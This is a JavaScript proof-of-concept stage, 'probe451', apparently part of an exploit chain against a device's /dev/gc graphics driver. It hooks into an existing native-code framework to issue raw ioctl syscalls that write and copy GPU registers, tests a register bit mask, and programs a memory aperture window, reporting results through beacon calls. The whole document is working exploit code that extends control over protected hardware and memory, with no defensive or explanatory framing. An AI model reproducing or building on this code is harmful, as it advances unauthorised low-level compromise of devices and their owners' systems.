// probe451 — test the scratch bit0 mask, then program an EVEN aperture HIGH.
// probe449: wrote 0x1235 via 0x226e scratch, read back 0x1234. If the scratch
// drops bit0, probe448's 0x2986=0x1C01 became 0x1C00 (zero-size window). Fix:
// use HIGH=0x1C02 -> window [0x70000000,0x70080000).
// Rounds: 0 open | 1-5 bit0 test on 0x2985 | 6-14 program+readback | 15 summary
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let bit0 = 0, high = 0;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function regwriteframe(reg, value) {
  zero(F);
  write32(F + 0x30, 0xc0021000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0x80000000); write32(F + 0x3c, 0);
  write32(F + 0x04, 0xc0033700); write32(F + 0x08, 0x00100000); write32(F + 0x0c, reg);
  write32(F + 0x10, 0); write32(F + 0x14, value); write32(F + 0x18, 0); write32(F + 0x1c, 0);
}
function copyframe(ctrl, src, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000); write32(F + 0x08, 0xc0044000); write32(F + 0x0c, ctrl);
  write32(F + 0x10, src); write32(F + 0x14, 0); write32(F + 0x18, dst); write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 16;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { regwriteframe(0x226e, 0x1235); return [FR('b1'), RD('bf1'), CL('bc1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) { copyframe(0x00100000, 0x226e, 0x2985); return [FR('b2'), RD('bf2'), CL('bc2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 3) { regwriteframe(0x226e, 0xBEEF); return [FR('b3'), RD('bf3'), CL('bc3'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) { copyframe(0x00000000, 0x2985, 0x226e); return [FR('b4'), RD('bf4'), CL('bc4'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 5) return [RD('b5'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 6) { regwriteframe(0x226e, 0x1C00); return [FR('l1'), RD('lf1'), CL('lc1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 7) { copyframe(0x00100000, 0x226e, 0x2985); return [FR('l2'), RD('lf2'), CL('lc2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 8) { regwriteframe(0x226e, 0x1C02); return [FR('h1'), RD('hf1'), CL('hc1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 9) { copyframe(0x00100000, 0x226e, 0x2986); return [FR('h2'), RD('hf2'), CL('hc2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 10) { regwriteframe(0x226e, 3); return [FR('i1'), RD('if1'), CL('ic1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 11) { copyframe(0x00100000, 0x226e, 0x2841); return [FR('i2'), RD('if2'), CL('ic2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 12) { regwriteframe(0x226e, 0xBEEF); return [FR('r1'), RD('rf1'), CL('rc1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 13) { copyframe(0x00000000, 0x2986, 0x226e); return [FR('r2'), RD('rf2'), CL('rc2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 14) return [RD('r3'), { address: t.errno_fn, args: [], tag: 'errno' }];
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const val = () => Number((u64(ro) >> 8n) & 0xffffffffn);
  if (R === 0) { fd = n(v[1]); return false; }
  if (R === 5) { bit0 = val(); beacon('P451B', `0x2985(0x1235)=0x${bit0.toString(16)}|masked=${bit0 === 0x1234 ? 1 : 0}`); return false; }
  if (R === 14) { high = val(); beacon('P451H', `0x2986=0x${high.toString(16)}`); return false; }
  if (R === 15) { beacon('P451', `bit0=0x${bit0.toString(16)}|high=0x${high.toString(16)}|window=${high === 0x1C02 ? '70000000-70080000' : 'unset'}`); return false; }
  return false;
}
function poc_finish() {}
